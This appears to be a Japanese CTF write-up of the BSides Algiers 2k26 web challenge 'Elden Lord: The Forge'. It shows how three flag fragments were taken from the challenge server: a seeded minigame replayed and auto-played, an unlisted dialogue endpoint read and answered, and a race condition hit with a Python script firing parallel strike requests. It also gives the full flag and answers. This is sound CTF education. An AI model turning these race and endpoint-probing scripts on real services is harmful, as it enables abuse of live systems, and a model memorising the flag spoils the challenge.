---
title: "かけらごとの 3 つの穴を突く｜BSides Algiers 2k26 The Forge writeup"
slug: bsides-2k26-web-elden-lord-the-forge
date: 2026-12-19
kind: writeup
field: security
summary: "配布物なしのサイトから 3 つのかけらを集める問題。種の分かるミニゲームの先読み、選択肢に出ない番号の台詞、同時に斬る競合状態の 3 つの穴を順に突いてフラグを組み立てた記録。"
comment: "配布物なしで 3 つの穴を順に見つけるのは、本物の診断にちょっと近い。競合状態のかけらが一番手こずった。"
draft: true
status: "⏳ 2026/12/30 公開予定"
queue: 6
---

BSides Algiers 2k26 CTF の web の問題「Elden Lord: The Forge」の writeup。フラグが 3 つのかけらに分かれていて、かけらごとに別の穴（先読みできるゲーム・隠れた番号・競合状態）を突く。

> Arise now, ye Tarnished, ye dead who yet live. Win the iron too great to be called a sword in Caelid,
> wring a thief's forgotten oath from his silence, and fell the Fell Omen at Stormveil's gate.
> Forge the three fragments into one.

- 接続先: `https://web-elden-lord.challenges.bsides.shellmates.club`
- 配布物: なし（中身の見えないサーバーを外から調べる問題）
- タグ: web, client-side-trust, deterministic-replay, hidden-endpoint, race-condition
- フラグ: `shellmates{dr4g0n_sl4y3r_b0rn_ch0s3n_f3ll_0m3n}`

フラグは 3 つのかけらに分かれていて、サーバーが返すのはかけらだけ。3 つを `_` でつないで `shellmates{}` に入れる。

## 最初に見たもの

トップはログイン画面。応答のヘッダーから構成が分かる。

```
Server: EldenPortalProxy
X-Powered-By: Express
```

Express（Node.js の Web の枠組み）の前に、独自のプロキシが 1 枚かぶさっている。登録（`POST /register`）してログインすると地図（`/home`）に出る。地図のページには、今どこまで進んだかが JSON で埋めてある。

```
{"stage":"humanoid","at":"origin","to":"origin","revealed":"none","humanoid":true,"trapped":false,"sword":false}
```

プロフィール（`/profile`）に「Fragments of the Forge」という欄があり、3 つのかけらの出どころが書いてある。

| 番号 | 出どころ |
|---|---|
| I | The carriage in Caelid（Caelid の馬車） |
| II | Patches, keeping an oath（Patches が誓いを守る） |
| III | The note, opened on Margit at Stormveil（Margit を倒すと開く書きつけ） |

ページが読み込むスクリプトを順に読んで、API を洗い出した。

| 経路 | 役目 |
|---|---|
| `POST /api/prologue/complete` | 序章を終える（先へ進む前提） |
| `GET /api/patches/menu`・`GET /api/patches/line/<番号>` | Patches の選択肢と台詞 |
| `POST /api/caelid/begin`・`POST /api/caelid/finish` | Caelid のミニゲームの開始と結果の提出 |
| `POST /api/roundtable/redeem` | かけらの言葉を言って品物を受け取る |
| `POST /api/hewg/hone` | 剣を鍛える |
| `POST /api/margit/provoke`・`POST /api/margit/strike` | Margit との戦い |
| `POST /api/filter` | 店の品物の絞り込み（今回は使わない） |

進む順番は一本道: 序章 → Caelid で剣（かけら I）→ Patches の誓いで石（かけら II）→ Hewg が剣を鍛える → Margit（かけら III）。

## 穴

かけらごとに、別々の穴が 1 つずつある。

1. **Caelid: ゲームの乱数の種（seed）をサーバーが先に教える。** サーバーは、送られてきた入力の記録を自分でも再生して勝ち負けを決めるので、結果の偽造はできない。ただし、ゲームのロジックは `/game/caelid-sim.js` に全部あり、乱数は seed だけで決まる。seed を受け取った時点で、敵がいつ・どちらから来るかが手元で全部分かる。
2. **Patches: 選択肢に出ない台詞を、番号で直接取れる。** 台詞は `/api/patches/line/<番号>` で 1 つずつ取る作りで、画面の選択肢に出ない番号もそのまま返ってくる。
3. **Margit: 「斬ってよいか」の確認と「体力を減らす」処理が結び付いていない（競合状態）。** 同時に届いた要求が、どれも確認を通ってしまう。

## 攻め方

### 0. 準備

登録・ログインのあと、序章を終える。これをしないと「HUMANOID」のままで先に進めない。

```
$ curl -b jar -H 'Content-Type: application/json' -d '{}' $U/api/prologue/complete
{"type":"TARNISHED","changed":true}
```

### 1. かけら I — Caelid のミニゲームを、先読みで完走する

`/game/caelid-sim.js` の冒頭に、仕組みが書いてある。

```js
// This file is the whole game *logic*. The browser runs it to play; the server
// runs the very same file to replay a submitted run and decide whether the
// Greatsword is earned. The client only ever sends the buttons it held on each
// tick; the outcome is recomputed server-side from a seed the server chose.
```

1 秒 60 コマ（tick）で、コマごとに押していたボタンを記録して送る。開始の応答に seed が入っている。

```
begin { runId: 'a316ccc57e903c3baaaeeea717d9d39f', seed: 3438015468, tickHz: 60 }
```

同じファイルを手元の Node.js で読み込み、`createSim(seed)` で同じ状態を作る。シミュレーションの状態には、今の攻撃の中身（`s.atk`）がそのまま入っている。本来は音で聞き分けるはずの「どちらから・いつ当たるか」を、数字で読める。

押すタイミングは、判定の式から逆算した。

- **追跡（hunt）**: 回避が効くのは、転がり始めてから 2〜14 コマ目（`IF0: 2, IF1: 14`）。当たる 9 コマ前に回避を押すと、当たる瞬間がちょうど 8 コマ目になる。向きは `needed()` が返す（犬は反対側へ、カラスは来る側へ）。回避に成功するたびに次の区間へ進むので、走る必要はない。8 回よければ箱に着く。
- **箱（chest）**: 160 コマ以内に、開けるボタンを 18 回押す（`CHEST_T: 160, MASH_NEED: 18`）。「押した瞬間」だけ数えるので、1 コマおきに押す・離すを繰り返す。
- **最後の 1 匹（final）**: 当たるまでの残りが 8〜26 コマのときに斬れば勝ち（`STRIKE_LATE: 8, STRIKE_EARLY: 26`）。残り 15 コマで斬る。

```js
const s = G.createSim(b.seed);
while (s.status === 'play') {
  let inp = 0;
  const a = s.atk;
  if (s.phase === 'hunt') {
    if (a && a.t === a.strike - 9) {
      const want = G.needed(a.kind, a.side);
      inp = G.IN.DODGE | (want < 0 ? G.IN.LEFT : G.IN.RIGHT);
    }
  } else if (s.phase === 'chest') {
    inp = (s.tick % 2) ? G.IN.ACT : 0;
  } else if (s.phase === 'final') {
    if (a && a.swing < 0 && a.t + 1 === a.strike - 15) inp = G.IN.ACT;
  }
  inputs.push(inp);
  G.step(s, inp);
}
```

提出には、入力の記録（`encodeInputs` で詰めたもの）と、最後の状態のハッシュ（`stateHash`）を付ける。どちらも同じファイルの関数をそのまま使った。

```
sim won null 2079 hp 100
200 {"ok":true,"ticks":2079,"hp":100,"firstTime":true,"fragment":1,"words":"dr4g0n_sl4y3r"}
```

かけら I は `dr4g0n_sl4y3r`。これを Roundtable で言うと、剣が自分のものになる。

```
$ curl -b jar -H 'Content-Type: application/json' -d '{"code":"dr4g0n_sl4y3r"}' $U/api/roundtable/redeem
{"ok":true,"item":"Greatsword","again":false,"text":"The Twin Maiden Husks bow. The Greatsword is brought from the carriage, and laid in thy keeping."}
```

### 2. かけら II — Patches の「忘れた誓い」

`/js/murkwater.js` に、台詞の番号の表がある。

```js
// Patches' words live on the server: the cave asks for them one at a time, by number.
const line = (id) => api(`/api/patches/line/${id}`);
const L = { greet: 1, who: 2, omen: 3, chest: 4, wares: 5, leave: 6, trap: 8, strange: 9, broke: 10, returned: 11 };
```

1〜11 のうち **7 だけが抜けている**。0〜13 を順に取ってみると、7 番だけ毛色が違い、誓いの話と 3 つの質問が返ってきた（0・12・13 は `Patches only shrugs.`）。

```
[7] {"id":7,"speaker":"Patches","text":"...Thou heardst that, didst thou? Fine. I'll tell it once, and never again. （中略） So I'll ask thee three things. Answer true, or thou'lt get nothing from me but my company.",
"questions":[
 "The woman who lifted thee out of the mire, beneath the hanging tree. What name did she give thee?",
 "The mercenaries carried a name of thee to every battlefield. A blade as black as thy temper. What do they call thee?",
 "The knight's house had a saying. He whispered it to the very end. 'Thou who art born of death, art...' Finish it."]}
```

答えの調べ方:

| 質問 | 答え | どう調べたか |
|---|---|---|
| 吊られた木の下で拾い上げた女が付けた名前 | `Guts` | 序章の字幕（`/video/prologue.vtt`）が「吊られた女の亡骸から生まれ、傭兵に育てられ、育ての親に売られた子」の話で、漫画『ベルセルク』の主人公ガッツの生い立ちそのもの。問題文の「剣と呼ぶには大きすぎる鉄」も同じ作品の言い回しで、地図のスクリプトにも `guts.png` という画像名がある |
| 傭兵たちが戦場に広めた呼び名（気性と同じく黒い刃） | `Black Swordsman` | 同じくガッツの通り名「黒い剣士」 |
| 騎士の家の言い伝えの続き | `chosen` | 字幕にそのまま書いてある: `Thou who art born of death, art chosen.` |

答えの送り先は、どのスクリプトにも書いていなかった。`/api/patches/oath`・`/answer`・`/swear` は無く（`Cannot POST`）、**同じ 7 番の経路に POST** で、`answers` という名前の配列にして送ったら通った。

```
$ curl -b jar -H 'Content-Type: application/json' \
    -d '{"answers":["Guts","Black Swordsman","chosen"]}' $U/api/patches/line/7
{"id":7,"speaker":"Patches","ok":true,"fragment":2,"words":"b0rn_ch0s3n","text":"...Well. I'll be damned. 'Tis thee. And that slab on thy back. （後略）"}
```

かけら II は `b0rn_ch0s3n`。これで石を受け取り、Hewg に剣を鍛えてもらう。鍛えると Margit のページ（`/margit`）が開く。

```
$ curl ... -d '{"code":"b0rn_ch0s3n"}' $U/api/roundtable/redeem
{"ok":true,"item":"Ancient Dragon Smithing Stone","again":false,"text":"（略）"}
$ curl ... -d '{}' $U/api/hewg/hone
{"ok":true,"honed":true,"text":"A dragon's stone. I've not struck one in an age... There. Plus twenty-five, （後略）"}
```

### 3. かけら III — Margit を、同時の一撃で倒す

Margit の体力は 500。`provoke`（挑発）で構えが開き、`strike`（斬る）が 1 回入る。もう一度挑発すると体力が満タンに戻るので、1 回ずつ押していては絶対に倒せない。

`/js/margit.js` の冒頭に、答えが書いてある。

```js
// His guard yields only to blows that land FASTER than one opening
// should allow: the stagger is checked, then the blade bites, and nothing binds the two.
// Strike him in parallel and every blow in that one breath lands.
```

「構えが開いているか」を確かめてから「体力を減らして構えを閉じる」までに間があり、その間に届いた要求は全部確認を通る。こういう穴を競合状態（レースコンディション）という。

要求を同時に届かせるために、先に接続を 12 本つないでおき、挑発を 1 回送ってから、12 本で一斉に `strike` を送った。

```python
conns = [http.client.HTTPSConnection(HOST, context=ssl.create_default_context()) for _ in range(N)]
for c in conns: c.connect()                     # 先につないでおく（つなぐ時間のずれを消す）
print('provoke', post(conns[0], '/api/margit/provoke'))
gate = threading.Barrier(N); out = [None] * N
def w(i):
    gate.wait(); out[i] = post(conns[i], '/api/margit/strike')   # 全員そろってから一斉に送る
```

## 実行結果

```
provoke {"ok":true,"hp":500,"max":500,"staggered":true,"text":"Thou feignest a stumble. The Fell Omen over-reaches, his guard flung wide — NOW."}
{"ok":true,"hp":320,"text":"The honed blade bites deep. The Fell Omen reels — and slams his guard shut."}
{"ok":true,"hp":140,"text":"The honed blade bites deep. The Fell Omen reels — and slams his guard shut."}
{"ok":true,"done":true,"won":true,"hp":0,"fragment":3,"words":"f3ll_0m3n","text":"Whoever bears this sword, know that it was not forged for thee alone. The last of what was promised is written here: the note, gone sticky and red, falls open in thy hand."}
（同じ応答があと 8 本。1 本は接続を切られて応答なし）
```

1 発で 180 減る（500 → 320 → 140 → 0）。3 発入れば倒れるところに、11 発が通った。かけら III は `f3ll_0m3n`。

プロフィールの欄に 3 つが I・II・III の順で並ぶ。

```
I    dr4g0n_sl4y3r   The carriage in Caelid
II   b0rn_ch0s3n     Patches, keeping an oath
III  f3ll_0m3n       The note, opened on Margit at Stormveil
```

この順に `_` でつないだ `shellmates{dr4g0n_sl4y3r_b0rn_ch0s3n_f3ll_0m3n}` を送って、1 回目で正解だった。

## つまずいた点

- **Caelid は、速すぎる提出を弾く。** 計算は一瞬で終わるので、すぐに提出したら `{"ok":false,"error":"Time ran too fast in Caelid. The grace does not answer haste."}` が返った。開始から提出までの実時間を見ている。2079 コマは約 35 秒なので、45 秒待ってから提出したら通った。
- **JSON を送るときは `Content-Type: application/json` を正しく付ける。** シェルの変数に `-H Content-Type:application/json` を入れて使い回したら、1 つの引数として渡ってしまい、ヘッダーが壊れて `{"error":"Unauthorized"}` が返った。ログインが切れたように見えるが、原因はヘッダー。
- **サーバーは完成したフラグを返さない。** `shellmates{` という文字列は、プロフィールの入力欄の例（`shellmates{...}`）にしか出てこない。つなぎ方の説明も見つからなかったので、かけらの中が `_` 区切りなのに合わせて `_` でつないだ。
- この大会では、目に見えない文字で偽のフラグが埋めてあることがある。3 つのかけらは、成功の応答の `words` という項目と、画面にふつうに出る要素の両方にあり、中身が印字できる ASCII だけであることをバイト列で確かめてから使った。

## 学び

- 「結果はサーバーで再計算する」作りは、結果の偽造は防げる。けれども、乱数の種を先に渡してロジックも公開していると、先読みして完璧に操作する自動プレイは防げない。実時間の検査も、待てば済む。
- 番号で 1 つずつ取る API は、**表から抜けている番号**が隠し物の目印になる。画面に出ない＝取れない、ではない。
- GET で読める経路は、同じ経路への POST も試す。
- 「確認してから書き換える」処理は、同時に送ると全部が確認を通ることがある。先に接続をつないでおき、合図でそろえて送ると当たりやすい。
- クライアント側のスクリプトのコメントは最初に全部読む。今回は 3 つのうち 2 つで、穴の説明がコメントにそのまま書いてあった。
